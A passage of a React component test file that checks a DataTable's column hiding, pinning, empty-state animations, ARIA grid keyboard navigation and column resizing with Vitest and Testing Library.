      // ID column (and its data) is still there -- only Name was hidden.
      expect(screen.getByRole('columnheader', { name: 'ID' })).toBeInTheDocument();
      expect(screen.queryByText('Item 1')).not.toBeInTheDocument();
      expect(screen.getByText('1')).toBeInTheDocument();
    });

    it('re-checking a hidden column brings its header and body cells back', async () => {
      render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} columnVisibility rowKey={r => r.id} />);
      await openColumnsMenu();
      fireEvent.click(screen.getByRole('menuitemcheckbox', { name: 'Name' }));
      await closeColumnsMenu();
      expect(screen.queryByRole('columnheader', { name: 'Name' })).not.toBeInTheDocument();

      await openColumnsMenu();
      fireEvent.click(screen.getByRole('menuitemcheckbox', { name: 'Name' }));
      await closeColumnsMenu();
      expect(screen.getByRole('columnheader', { name: 'Name' })).toBeInTheDocument();
    });

    it('defaultHiddenColumns seeds a column as hidden from the very first render', async () => {
      render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} columnVisibility defaultHiddenColumns={['name']} rowKey={r => r.id} />);
      expect(screen.queryByRole('columnheader', { name: 'Name' })).not.toBeInTheDocument();
      await openColumnsMenu();
      expect(screen.getByRole('menuitemcheckbox', { name: 'Name' })).toHaveAttribute('aria-checked', 'false');
    });

    it('supports a controlled hiddenColumns, calling onHiddenColumnsChange instead of managing its own state', async () => {
      const onHiddenColumnsChange = vi.fn();
      const { rerender } = render(
        <DataTable data={testData} columns={testColumns} defaultPageSize={10} columnVisibility hiddenColumns={[]} onHiddenColumnsChange={onHiddenColumnsChange} rowKey={r => r.id} />
      );
      await openColumnsMenu();
      fireEvent.click(screen.getByRole('menuitemcheckbox', { name: 'Name' }));
      await closeColumnsMenu();
      expect(onHiddenColumnsChange).toHaveBeenLastCalledWith(['name']);
      // Still visible -- the parent hasn't re-rendered with the new value yet.
      expect(screen.getByRole('columnheader', { name: 'Name' })).toBeInTheDocument();

      rerender(
        <DataTable data={testData} columns={testColumns} defaultPageSize={10} columnVisibility hiddenColumns={['name']} onHiddenColumnsChange={onHiddenColumnsChange} rowKey={r => r.id} />
      );
      expect(screen.queryByRole('columnheader', { name: 'Name' })).not.toBeInTheDocument();
    });

    it('emits datatable:columns_changed with this table\'s id and the FULL current hidden-column set', async () => {
      const handler = vi.fn();
      const unsub = aiBus.on('datatable:columns_changed', handler);
      render(<DataTable id="columns-table" data={testData} columns={testColumns} defaultPageSize={10} columnVisibility />);
      try {
        await openColumnsMenu();
        fireEvent.click(screen.getByRole('menuitemcheckbox', { name: 'ID' }));
        expect(handler).toHaveBeenLastCalledWith({ id: 'columns-table', hiddenColumns: ['id'] });
      } finally {
        unsub();
      }
    });

    it('hiding a column shrinks aria-colcount by exactly one', async () => {
      render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} columnVisibility rowKey={r => r.id} />);
      const grid = screen.getByRole('grid');
      const before = Number(grid.getAttribute('aria-colcount'));

      await openColumnsMenu();
      fireEvent.click(screen.getByRole('menuitemcheckbox', { name: 'Name' }));
      expect(Number(grid.getAttribute('aria-colcount'))).toBe(before - 1);
    });

    it('disables the last remaining visible column so it cannot be hidden', async () => {
      // testColumns has exactly two hideable columns (ID, Name) and no
      // pinned ones -- hiding Name leaves ID as the table's only visible
      // column, which must become disabled in the menu the instant that
      // happens. e2e/datatable-column-visibility.spec.ts's own "cannot hide
      // the last remaining visible column" test only confirms the guard
      // doesn't misfire when pinned columns already guarantee the floor
      // (demo/App.tsx always has two pinned columns) -- this is the one
      // that actually exercises the disabling itself, against a table with
      // no pinned columns to fall back on.
      render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} columnVisibility rowKey={r => r.id} />);
      await openColumnsMenu();
      fireEvent.click(screen.getByRole('menuitemcheckbox', { name: 'Name' }));

      const idItem = screen.getByRole('menuitemcheckbox', { name: 'ID' });
      expect(idItem).toHaveAttribute('aria-checked', 'true');
      expect(idItem).toHaveAttribute('data-disabled');

      // Clicking a disabled CheckboxItem is a real no-op -- ID stays visible.
      fireEvent.click(idItem);
      await closeColumnsMenu();
      expect(screen.getByRole('columnheader', { name: 'ID' })).toBeInTheDocument();
    });

    it('CSV export only includes currently visible columns', async () => {
      const createObjectURL = vi.fn((blob: Blob) => {
        capturedBlob = blob;
        return 'blob:mock-url';
      });
      let capturedBlob: Blob | undefined;
      const originalCreate = URL.createObjectURL;
      const originalRevoke = URL.revokeObjectURL;
      URL.createObjectURL = createObjectURL as any;
      URL.revokeObjectURL = vi.fn() as any;
      const clickSpy = vi.spyOn(HTMLAnchorElement.prototype, 'click').mockImplementation(() => {});
      try {
        render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} columnVisibility csvExport rowKey={r => r.id} />);
        await openColumnsMenu();
        fireEvent.click(screen.getByRole('menuitemcheckbox', { name: 'Name' }));
        await closeColumnsMenu();
        fireEvent.click(screen.getByRole('button', { name: 'Export CSV' }));
        const text = await capturedBlob!.text();
        expect(text.replace(/^\uFEFF/, '').split('\r\n')[0]).toBe('ID');
      } finally {
        clickSpy.mockRestore();
        URL.createObjectURL = originalCreate;
        URL.revokeObjectURL = originalRevoke;
      }
    });
  });

  describe('column pin/freeze (issue #341)', () => {
    // jsdom has no real layout engine -- getBoundingClientRect() always
    // returns all-zero rects, so useTableColumnPinning's own real pixel
    // offset measurement can't be meaningfully asserted here (see
    // e2e/datatable-column-pinning.spec.ts for that, a real browser).
    // What jsdom CAN verify: the CSS `position: sticky` is applied at all,
    // that render ORDER moves a pinned column to its own edge regardless of
    // its declared position, and that the selection/rowCommands columns
    // auto-pin alongside a pinned data column -- all DOM-shape assertions,
    // not layout-dependent ones.
    const pinnableColumns: Column<TestItem>[] = [
      { key: 'id', title: 'ID', sortable: true, pinned: 'left' },
      { key: 'name', title: 'Name', sortable: true },
    ];

    it('a pinned column gets position: sticky; an unpinned one does not', () => {
      render(<DataTable data={testData} columns={pinnableColumns} defaultPageSize={10} rowKey={r => r.id} />);
      expect(screen.getByRole('columnheader', { name: 'ID' })).toHaveStyle({ position: 'sticky', left: '0px' });
      expect(screen.getByRole('columnheader', { name: 'Name' })).not.toHaveStyle({ position: 'sticky' });
    });

    it('a right-pinned column gets position: sticky with a right offset, not a left one', () => {
      const cols: Column<TestItem>[] = [
        { key: 'id', title: 'ID', sortable: true },
        { key: 'name', title: 'Name', sortable: true, pinned: 'right' },
      ];
      render(<DataTable data={testData} columns={cols} defaultPageSize={10} rowKey={r => r.id} />);
      expect(screen.getByRole('columnheader', { name: 'Name' })).toHaveStyle({ position: 'sticky', right: '0px' });
    });

    it('reorders a pinned column to its own edge in DOM order, regardless of its position in `columns`', () => {
      // "Name" is declared SECOND but pinned left -- it must render FIRST
      // among the data columns (right after the header's own leading
      // cells), not in its originally-declared position. This is the
      // exact real-browser-confirmed fix for a genuine sticky-positioning
      // rendering bug (a non-sticky cell sitting between two sticky ones
      // in the same row renders with a wrong stuck offset) -- see
      // DataTable.tsx's own `displayColumns` comment for the full account.
      const cols: Column<TestItem>[] = [
        { key: 'id', title: 'ID', sortable: true },
        { key: 'name', title: 'Name', sortable: true, pinned: 'left' },
      ];
      render(<DataTable data={testData} columns={cols} defaultPageSize={10} rowKey={r => r.id} />);
      const headers = screen.getAllByRole('columnheader').map(h => h.textContent);
      expect(headers).toEqual(['Name', 'ID']);
    });

    it('the selection column auto-pins (sticky, left: 0) when a data column is pinned left', () => {
      render(<DataTable data={testData} columns={pinnableColumns} defaultPageSize={10} rowKey={r => r.id} selectable />);
      const selectAllCheckbox = screen.getByRole('checkbox', { name: 'Select all rows on this page' });
      expect(selectAllCheckbox.closest('th')).toHaveStyle({ position: 'sticky', left: '0px' });
    });

    it('the selection column does NOT pin when no data column is pinned left', () => {
      const cols: Column<TestItem>[] = [{ key: 'id', title: 'ID', sortable: true }, { key: 'name', title: 'Name', sortable: true }];
      render(<DataTable data={testData} columns={cols} defaultPageSize={10} rowKey={r => r.id} selectable />);
      const selectAllCheckbox = screen.getByRole('checkbox', { name: 'Select all rows on this page' });
      expect(selectAllCheckbox.closest('th')).not.toHaveStyle({ position: 'sticky' });
    });

    it('the rowCommands actions column auto-pins (sticky, right: 0) when a data column is pinned right', () => {
      const cols: Column<TestItem>[] = [{ key: 'id', title: 'ID', sortable: true, pinned: 'right' }, { key: 'name', title: 'Name', sortable: true }];
      render(
        <DataTable data={testData} columns={cols} defaultPageSize={10} rowKey={r => r.id} rowCommands={[{ id: 'view', label: 'View' }]} />
      );
      const actionsHeader = screen.getByText('Row actions').closest('th');
      expect(actionsHeader).toHaveStyle({ position: 'sticky', right: '0px' });
    });

    it('data-ai-grid-col coordinates stay contiguous (0..N-1) after reordering for pinning', () => {
      const cols: Column<TestItem>[] = [
        { key: 'id', title: 'ID', sortable: true },
        { key: 'name', title: 'Name', sortable: true, pinned: 'left' },
      ];
      render(<DataTable data={testData} columns={cols} defaultPageSize={10} rowKey={r => r.id} />);
      // 'Name' rendered first (pinned) -> data-ai-grid-col 0; 'ID' second -> 1.
      const nameButton = screen.getByRole('button', { name: /^Name/ });
      const idButton = screen.getByRole('button', { name: /^ID/ });
      expect(nameButton).toHaveAttribute('data-ai-grid-col', '0');
      expect(idButton).toHaveAttribute('data-ai-grid-col', '1');
    });

    it('body cells for a pinned column also get position: sticky', () => {
      render(<DataTable data={testData} columns={pinnableColumns} defaultPageSize={10} rowKey={r => r.id} />);
      const firstBodyCell = screen.getByText('1').closest('td');
      expect(firstBodyCell).toHaveStyle({ position: 'sticky', left: '0px' });
    });
  });

  describe('empty state', () => {
    it('renders emptyState in place of the row set when data is empty', () => {
      render(<DataTable data={[]} columns={testColumns} emptyState={<span>Nothing here yet</span>} />);
      expect(screen.getByText('Nothing here yet')).toBeInTheDocument();
    });

    it('renders no emptyState content when data is non-empty, even if emptyState is given', () => {
      render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} emptyState={<span>Nothing here yet</span>} />);
      expect(screen.queryByText('Nothing here yet')).not.toBeInTheDocument();
      expect(screen.getByText('Item 1')).toBeInTheDocument();
    });

    it('renders nothing extra (previous behavior: an empty row area) when emptyState is omitted', () => {
      const { container } = render(<DataTable data={[]} columns={testColumns} />);
      const tbody = container.querySelector('tbody')!;
      expect(tbody.querySelectorAll('tr')).toHaveLength(0);
    });

    it('the emptyState cell spans every column, including the selection checkbox column when selectable', () => {
      render(<DataTable data={[]} columns={testColumns} selectable emptyState={<span>Nothing here yet</span>} />);
      const cell = screen.getByText('Nothing here yet').closest('td')!;
      expect(cell).toHaveAttribute('colSpan', String(testColumns.length + 1));
    });

    it('the pagination footer still renders correctly ("0 of 0") alongside emptyState', () => {
      render(<DataTable data={[]} columns={testColumns} emptyState={<span>Nothing here yet</span>} />);
      expect(screen.getByText('Showing 0 to 0 of 0 entries')).toBeInTheDocument();
    });

    it('passes the standing axe scan with emptyState rendered', async () => {
      render(<DataTable data={[]} columns={testColumns} emptyState={<span>Nothing here yet</span>} />);
      expect(await axe(document.body)).toHaveNoViolations();
    });

    // Crossfade (issue #371) -- an instant hard swap between the emptyState
    // placeholder and the real row set used to have no transition at all.
    // A plain CSS `animation` (not Presence -- see this wrapper's own
    // comment on why a true two-sided overlap isn't achievable inside a
    // valid <tbody>), reusing the already-shared `ai-scale-in` keyframe and
    // the same --ai-duration-* tokens the focus-ring fade/Toast's own
    // animations already use (which collapse to 0s under reducedMotion
    // automatically, with no separate branch needed here).
    it('crossfades the emptyState placeholder in via the shared ai-scale-in keyframe', () => {
      render(<DataTable data={[]} columns={testColumns} emptyState={<span>Nothing here yet</span>} />);
      const wrapper = screen.getByText('Nothing here yet').parentElement as HTMLElement;
      expect(wrapper.style.animation).toContain('ai-scale-in');
      // #1308 A6: closed timing terms, no literal fallback.
      expect(wrapper.style.animation).toContain('var(--ai-duration-normal)');
      expect(wrapper.style.animation).toContain('var(--ai-easing)');
    });

    // Regression: reported directly -- clicking "Load Data" from the
    // empty view "just slams" the real grid into place, no transition at
    // all. The OTHER direction of the crossfade above: this one only ever
    // played on ARRIVING at empty, nothing played on LEAVING it. Uses
    // ai-fade-in (opacity only), not ai-scale-in -- this animation applies
    // directly to a real <tr>, and transform on a table row/cell has real
    // cross-browser rendering quirks the emptyState's own wrapper <div>
    // avoids by not being a table element at all.
    it('crossfades the real row set in via ai-fade-in when leaving the empty state', () => {
      const { rerender } = render(
        <DataTable data={[]} columns={testColumns} defaultPageSize={10} emptyState={<span>Nothing here yet</span>} />
      );
      expect(screen.getByText('Nothing here yet')).toBeInTheDocument();

      rerender(
        <DataTable data={testData} columns={testColumns} defaultPageSize={10} emptyState={<span>Nothing here yet</span>} />
      );

      const row = screen.getByText('Item 1').closest('tr') as HTMLElement;
      expect(row.style.animation).toContain('ai-fade-in');
      expect(row.style.animation).toContain('var(--ai-duration-normal)');
      expect(row.style.animation).toContain('var(--ai-easing)');
    });

    // The animation only ever applies on an actual empty->populated
    // TRANSITION, never on an ordinary first render that already has data.
    // The reset half. React in jsdom listens for the vendor-prefixed name
    // (jsdom's style object has the webkit-prefixed animation properties but
    // not the unprefixed ones), so a plain `animationend` is never seen --
    // that is why fireEvent.animationEnd looked like it "never fired". This
    // replaced a real-browser check that raced WebKit's late, batched
    // animation events and was patched three times (#508, #698, #776).
    const enterFromEmpty = () => {
      const { rerender } = render(
        <DataTable data={[]} columns={testColumns} defaultPageSize={10} emptyState={<span>Nothing here yet</span>} />
      );
      rerender(<DataTable data={testData} columns={testColumns} defaultPageSize={10} emptyState={<span>Nothing here yet</span>} />);
      const row = screen.getByText('Item 1').closest('tr') as HTMLElement;
      expect(row.style.animation).toContain('ai-fade-in');
      return row;
    };
    const animationEnd = (el: Element) => act(() => { el.dispatchEvent(new Event('webkitAnimationEnd', { bubbles: true })); });

    it("clears the entrance animation when the row's own animation ends", () => {
      const row = enterFromEmpty();
      animationEnd(row);
      expect(row.style.animation).toBe('');
    });

    it("a bubbled animationend from a nested child does not cut the row's entrance animation short", () => {
      const row = enterFromEmpty();
      // A consumer's cell content can carry its own animation (a Spinner, a
      // pulsing Badge); its animationend bubbles to the row.
      animationEnd(row.querySelector('td span, td div, td button') ?? row.querySelector('td')!);
      expect(row.style.animation).toContain('ai-fade-in');
    });

    it('does not apply the entrance animation on an ordinary render that was never empty to begin with', () => {
      render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} emptyState={<span>Nothing here yet</span>} />);
      const row = screen.getByText('Item 1').closest('tr') as HTMLElement;
      expect(row.style.animation).toBeFalsy();
    });
  });

  describe('grid keyboard navigation (issue #316)', () => {
    // Direct data-ai-grid-row/col queries -- deterministic and matches this
    // feature's own real contract exactly, rather than relying on text
    // content that can collide (both the "id" column and pagination text
    // render plain numbers).
    const cell = (container: HTMLElement, row: number, col: number): HTMLElement =>
      container.querySelector<HTMLElement>(`[data-ai-grid-row="${row}"][data-ai-grid-col="${col}"]`)!;

    it('marks the table a real ARIA grid, with aria-rowcount/colcount reflecting the FULL dataset, not just this page', () => {
      const { container } = render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} />);
      const table = container.querySelector('table')!;
      expect(table).toHaveAttribute('role', 'grid');
      // 1 header + all 50 rows across every page, not just this page's 10.
      expect(table).toHaveAttribute('aria-rowcount', '51');
      expect(table).toHaveAttribute('aria-colcount', '2');
    });

    it('selectable adds one to aria-colcount for the checkbox column', () => {
      const { container } = render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} selectable />);
      expect(container.querySelector('table')).toHaveAttribute('aria-colcount', '3');
    });

    it('gives each row a correct aria-rowindex -- header is always 1, body rows reflect their absolute position across pages', () => {
      render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} defaultPage={2} rowKey={r => r.id} />);
      const headerRow = screen.getByRole('button', { name: 'ID' }).closest('tr')!;
      expect(headerRow).toHaveAttribute('aria-rowindex', '1');
      // Page 2 (defaultPageSize 10), first row -- absolute row 12: 1 header + 10
      // rows from page 1 + this being the 1st row of page 2.
      const firstBodyRowOnPage2 = screen.getByText('Item 11').closest('tr')!;
      expect(firstBodyRowOnPage2).toHaveAttribute('aria-rowindex', '12');
    });

    it('excludes the virtualization spacer rows from the accessible row model (aria-hidden)', () => {
      const { container } = render(
        <DataTable data={testData} columns={testColumns} pagination={false} containerHeight={200} itemHeight={44} />
      );
      const spacerRows = container.querySelectorAll('tr[aria-hidden="true"]');
      // Scrolled to the very top -- only the bottom spacer exists yet.
      expect(spacerRows.length).toBeGreaterThan(0);
      spacerRows.forEach(row => expect(row).not.toHaveAttribute('aria-rowindex'));
    });

    it('starts with roving tabindex on the first header cell only', () => {
      const { container } = render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} />);
      expect(cell(container, 0, 0)).toHaveAttribute('tabindex', '0');
      expect(cell(container, 0, 1)).toHaveAttribute('tabindex', '-1');
    });

    it('ArrowRight/ArrowLeft move the roving tabindex and real focus across header cells', () => {
      const { container } = render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} />);
      const idHeader = cell(container, 0, 0);
      const nameHeader = cell(container, 0, 1);
      act(() => idHeader.focus());

      fireEvent.keyDown(idHeader, { key: 'ArrowRight' });
      expect(nameHeader).toHaveAttribute('tabindex', '0');
      expect(nameHeader).toHaveFocus();
      expect(idHeader).toHaveAttribute('tabindex', '-1');

      fireEvent.keyDown(nameHeader, { key: 'ArrowLeft' });
      expect(idHeader).toHaveAttribute('tabindex', '0');
      expect(idHeader).toHaveFocus();
    });

    it('ArrowDown/ArrowUp move focus between the header and the same column in body rows', () => {
      const { container } = render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} rowKey={r => r.id} />);
      const idHeader = cell(container, 0, 0);
      act(() => idHeader.focus());

      fireEvent.keyDown(idHeader, { key: 'ArrowDown' });
      const firstBodyIdCell = cell(container, 1, 0);
      expect(firstBodyIdCell).toHaveAttribute('tabindex', '0');
      expect(firstBodyIdCell).toHaveFocus();

      fireEvent.keyDown(firstBodyIdCell, { key: 'ArrowUp' });
      expect(idHeader).toHaveAttribute('tabindex', '0');
      expect(idHeader).toHaveFocus();
    });

    it('ArrowDown/ArrowUp do not move focus past the grid boundary', () => {
      const { container } = render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} />);
      const idHeader = cell(container, 0, 0);
      act(() => idHeader.focus());
      fireEvent.keyDown(idHeader, { key: 'ArrowUp' }); // already at row 0
      expect(idHeader).toHaveAttribute('tabindex', '0');
      expect(idHeader).toHaveFocus();
    });

    it('Home/End move focus to the first/last cell of the CURRENT row only', () => {
      const { container } = render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} />);
      const nameHeader = cell(container, 0, 1);
      act(() => nameHeader.focus());

      fireEvent.keyDown(nameHeader, { key: 'Home' });
      expect(cell(container, 0, 0)).toHaveFocus();

      fireEvent.keyDown(cell(container, 0, 0), { key: 'End' });
      expect(cell(container, 0, 1)).toHaveFocus();
    });

    it('Ctrl+Home/Ctrl+End move focus to the first/last cell of the whole grid', () => {
      const { container } = render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} rowKey={r => r.id} />);
      const nameHeader = cell(container, 0, 1);
      act(() => nameHeader.focus());

      fireEvent.keyDown(nameHeader, { key: 'End', ctrlKey: true });
      // Last row on this page (defaultPageSize 10) is page-relative row 10, last column 1.
      expect(cell(container, 10, 1)).toHaveFocus();

      fireEvent.keyDown(cell(container, 10, 1), { key: 'Home', ctrlKey: true });
      expect(cell(container, 0, 0)).toHaveFocus();
    });

    it('clicking a cell directly (not via arrow keys) syncs the roving tabindex to it', () => {
      const { container } = render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} rowKey={r => r.id} />);
      const idHeader = cell(container, 0, 0);
      expect(idHeader).toHaveAttribute('tabindex', '0');

      const targetCell = cell(container, 3, 1);
      // A real .focus() call is what onFocus/focusin observes, same as a
      // mouse click would produce -- wrapped in act() per AGENTS.md's own
      // "raw DOM method call" case: unlike fireEvent, .focus() isn't
      // auto-wrapped, so the resulting state update needs this to commit
      // synchronously before the assertions below read it.
      act(() => targetCell.focus());
      expect(targetCell).toHaveAttribute('tabindex', '0');
      expect(idHeader).toHaveAttribute('tabindex', '-1');
    });

    it('navigating to a row outside the current virtualization window scrolls it into view, then focuses it once rendered', async () => {
      // itemHeight=44, containerHeight=200 -> only a handful of rows render
      // initially. Row 30 (well outside that window) exercises the
      // scroll-then-focus path described in useTableKeyboardNav's own
      // header comment.
      const { container } = render(
        <DataTable data={testData} columns={testColumns} pagination={false} containerHeight={200} itemHeight={44} rowKey={r => r.id} />
      );
      const idHeader = cell(container, 0, 0);
      act(() => idHeader.focus());

      fireEvent.keyDown(idHeader, { key: 'End', ctrlKey: true });

      // jsdom does not natively dispatch a `scroll` event just because a
      // script wrote `.scrollTop` (real browsers do) -- the production
      // code relies on that real-browser behavior to drive its existing
      // onScroll -> setScrollTop -> re-render pipeline. Firing it
      // explicitly here simulates what a real browser does on its own,
      // so this test exercises this feature's actual logic (did it scroll
      // to the right place, does the pending focus resolve once the
      // target row exists) rather than a jsdom quirk unrelated to it.
      const scrollBody = container.querySelector('table')!.parentElement as HTMLElement;
      expect(scrollBody.scrollTop).toBe(49 * 44); // row 50 (index 49), top-aligned
      fireEvent.scroll(scrollBody, { target: { scrollTop: scrollBody.scrollTop } });
      await act(async () => {
        await new Promise(resolve => requestAnimationFrame(resolve));
      });

      expect(cell(container, 50, 1)).toHaveFocus();
    });

    // Both regressions below were real findings from Gemini's review of the
    // PR that introduced this feature -- confirmed and fixed, not just
    // acted on blindly, per this repo's own "evaluate every finding"
    // discipline.

    it('regression: focusing a custom column.render cell\'s own nested interactive element still syncs the roving tabindex correctly', () => {
      const columnsWithButton: Column<TestItem>[] = [
        { key: 'id', title: 'ID', sortable: true },
        { key: 'name', title: 'Name', render: () => <button type="button">Action</button> },
      ];
      const { container } = render(<DataTable data={testData} columns={columnsWithButton} defaultPageSize={10} />);
      const idHeader = cell(container, 0, 0);
      expect(idHeader).toHaveAttribute('tabindex', '0');

      // The actual focusable element here is the nested <button> the
      // custom render produced, not the <td> wrapper that carries
      // data-ai-grid-row/col -- handleFocus has to resolve up via closest()
      // to find it, since e.target itself won't carry those attributes.
      // Scoped to row 1's own cell specifically -- every row renders an
      // identical "Action" button, so a global screen query would be
      // ambiguous.
      const wrappingCell = cell(container, 1, 1);
      const nestedButton = wrappingCell.querySelector('button')!;
      act(() => nestedButton.focus());

      expect(wrappingCell).toHaveAttribute('tabindex', '0');
      expect(idHeader).toHaveAttribute('tabindex', '-1');

      // Without the fix, a subsequent arrow key would compute its move
      // from a stale focusedRow/focusedCol (never updated by the failed
      // sync above) instead of from where focus actually is -- ArrowUp
      // should land on the SAME column's header (col 1, "Name"), not
      // col 0 (where focus would incorrectly still "be" if the sync had
      // silently failed).
      fireEvent.keyDown(nestedButton, { key: 'ArrowUp' });
      const nameHeader = cell(container, 0, 1);
      expect(nameHeader).toHaveAttribute('tabindex', '0');
      expect(nameHeader).toHaveFocus();
    });

    it('regression: does not hijack Arrow/Home/End when focus is on a real editable control inside a custom cell', () => {
      const columnsWithInput: Column<TestItem>[] = [
        { key: 'id', title: 'ID', sortable: true },
        { key: 'name', title: 'Name', render: () => <input aria-label="inline edit" defaultValue="edit me" /> },
      ];
      const { container } = render(<DataTable data={testData} columns={columnsWithInput} defaultPageSize={10} />);

      // Scoped to row 1's own cell -- every row renders an identical
      // "inline edit" input, so a global screen query would be ambiguous.
      const input = cell(container, 1, 1).querySelector('input')!;
      act(() => input.focus());

      // Native text-cursor movement, not grid navigation -- confirmed by
      // focus staying on the input itself (a hijack would move it to an
      // adjacent cell instead).
      fireEvent.keyDown(input, { key: 'ArrowLeft' });
      expect(input).toHaveFocus();
      fireEvent.keyDown(input, { key: 'Home' });
      expect(input).toHaveFocus();
      fireEvent.keyDown(input, { key: 'End' });
      expect(input).toHaveFocus();
    });
  });

  describe('column resize (issue #318)', () => {
    const resizableColumns: Column<TestItem>[] = [
      { key: 'id', title: 'ID' },
      { key: 'name', title: 'Name', resizable: true },
    ];

    const getHandle = (container: HTMLElement): HTMLElement => container.querySelector('[role="separator"]')!;

    it('renders no resize handle for a column that does not opt in', () => {
      const { container } = render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} />);
      expect(container.querySelector('[role="separator"]')).toBeNull();
    });

    it('renders a resize handle with the ARIA shape confirmed against the W3C APG Window Splitter pattern', () => {
      const { container } = render(<DataTable data={testData} columns={resizableColumns} defaultPageSize={10} />);
      const handle = getHandle(container);
      expect(handle).toHaveAttribute('role', 'separator');
      expect(handle).toHaveAttribute('aria-orientation', 'vertical');
      expect(handle).toHaveAttribute('aria-valuemin', '40'); // DEFAULT_MIN_COLUMN_WIDTH
      expect(handle).toHaveAttribute('tabindex', '0');
    });

    // Regression test for a real bug Gemini's review of this PR (#327)
    // caught: `resizableColumns`'s "Name" column has no pre-declared
    // numeric `width` -- getAriaValues (useTableColumnResize's own hook,
    // which only ever knows a column's raw `width` prop or a committed/
    // drag-preview override) used to fall back to announcing the MIN WIDTH
    // FLOOR (40) as aria-valuenow in this exact shape, a wrong number a
    // screen reader would read as the column's current width, then jump
    // straight past it on the very first arrow-key press.
    //
    // A second real regression, caught by this PR's own axe-core CI gate
    // once "Name" here became representative of a genuine "auto" column
    // (issue #539's fixed-vs-auto model): simply omitting aria-valuenow
    // whenever the hook doesn't know a real width is itself an
    // aria-required-attr violation for a role="separator" the instant a
    // resizable column legitimately has no declared width -- which is now
    // the STANDARD shape for any auto column, not a rare edge case. The
    // fix (DataTable.tsx's own renderResizeHandle) falls back to the same
    // getRedistributedColumnWidth() value already used to render the
    // column's real width, rather than leaving the attribute absent.
    //
    // jsdom has no real layout engine, so that redistribution's own
    // observedBodyWidth-derived fallback is permanently 0 here (see
    // getRedistributedColumnWidth's own header comment) -- a jsdom-only
    // artifact, not a real-browser value; e2e/datatable-column-resize.spec.ts
    // exercises the real, non-zero case. What matters for this test is that
    // it's a REAL, honestly-reported number (matching whatever DataTable
    // itself considers the column's current rendered width to be), not the
    // misleading min-width-floor number the original bug reported.
    it('regression: aria-valuenow reflects the column\'s real rendered width (not the wrong min-width floor) even before it has ever been resized', () => {
      const { container } = render(<DataTable data={testData} columns={resizableColumns} defaultPageSize={10} />);
      const handle = getHandle(container);
      expect(handle).toHaveAttribute('aria-valuenow', '0');

      const headerCell = handle.closest('th')!;
      headerCell.getBoundingClientRect = () => ({
        top: 0, left: 0, right: 150, bottom: 30, width: 150, height: 30, x: 0, y: 0, toJSON: () => {},
      });
      fireEvent.keyDown(handle, { key: 'ArrowRight' }); // measures real width (150), commits 150 + 10
      expect(handle).toHaveAttribute('aria-valuenow', '160');
    });

    // Not part of the roving-tabindex/data-grid-* coordinate model -- see
    // useTableKeyboardNav's own documented scope limit for custom
    // interactive cell content, reused here for the same reason.
    it('the resize handle is not part of the roving-tabindex grid coordinate model', () => {
      const { container } = render(<DataTable data={testData} columns={resizableColumns} defaultPageSize={10} />);
      const handle = getHandle(container);
      expect(handle).not.toHaveAttribute('data-ai-grid-row');
      expect(handle).not.toHaveAttribute('data-ai-grid-col');
    });

    // fireEvent.pointerDown/Move/Up, not mouseDown/Move/Up -- jsdom's
    // window has a real PointerEvent constructor (confirmed directly), so
    // the hook's own window-level listeners register for pointer events,
    // matching the real-browser-preferred path fixed below. See the
    // "does not double-commit" regression test for exactly why plain mouse
    // events alone would have masked the real bug this PR shipped with.
    it('dragging the handle resizes the column and commits once on release, not on every move tick', () => {
      const onColumnWidthsChange = vi.fn();
      const { container } = render(
        <DataTable data={testData} columns={resizableColumns} defaultPageSize={10} onColumnWidthsChange={onColumnWidthsChange} />
      );
      const handle = getHandle(container);
      const headerCell = handle.closest('th')!;
      headerCell.getBoundingClientRect = () => ({
        top: 0, left: 0, right: 150, bottom: 30, width: 150, height: 30, x: 0, y: 0, toJSON: () => {},
      });

      fireEvent.pointerDown(handle, { clientX: 100 });
      fireEvent.pointerMove(window, { clientX: 130 });
      // Live preview only -- the whole point of separating drag preview
      // state from committed state (see useTableColumnResize.ts's own
      // header comment) is to never flood onColumnWidthsChange mid-drag,
      // for the "persist to localStorage" use case the issue itself names.
      expect(onColumnWidthsChange).not.toHaveBeenCalled();

      fireEvent.pointerUp(window);
      expect(onColumnWidthsChange).toHaveBeenCalledTimes(1);
      expect(onColumnWidthsChange).toHaveBeenCalledWith({ name: 180 }); // 150 + (130 - 100)

      // A further move after pointerup shouldn't do anything -- listeners
      // were removed, same as Splitter's own established precedent.
      fireEvent.pointerMove(window, { clientX: 300 });
      expect(onColumnWidthsChange).toHaveBeenCalledTimes(1);
    });

    // Issue #402: the resize handle's own "active" background is accent,
    // not primary -- a momentary active-resize highlight distinct from
    // DataTable's own persistent row-selection color (which stays primary).
    it('the resize handle background resolves to the accent color while actively resizing, not primary', () => {
      const { container } = render(<DataTable data={testData} columns={resizableColumns} defaultPageSize={10} />);
      const handle = getHandle(container);
      // The accent/border color lives on the persistent thin indicator
      // line INSIDE the handle (issue reported directly: nothing marked
      // a resizable column's boundary before you'd already found and
      // hovered/dragged its narrow hit-zone), not on the wider,
      // background-less hit-zone div itself.
      const indicator = handle.querySelector('[aria-hidden="true"]') as HTMLElement;
      const headerCell = handle.closest('th')!;
      headerCell.getBoundingClientRect = () => ({
        top: 0, left: 0, right: 150, bottom: 30, width: 150, height: 30, x: 0, y: 0, toJSON: () => {},
      });

      expect(indicator.style.background).not.toContain('--ai-color-accent');

      fireEvent.pointerDown(handle, { clientX: 100 });
      expect(indicator.style.background).toContain('--ai-color-accent');

      fireEvent.pointerUp(window);
      expect(indicator.style.background).not.toContain('--ai-color-accent');
    });

    it('never shrinks a column below its minWidth floor while dragging', () => {
      const onColumnWidthsChange = vi.fn();
      const columnsWithMin: Column<TestItem>[] = [
        { key: 'id', title: 'ID' },
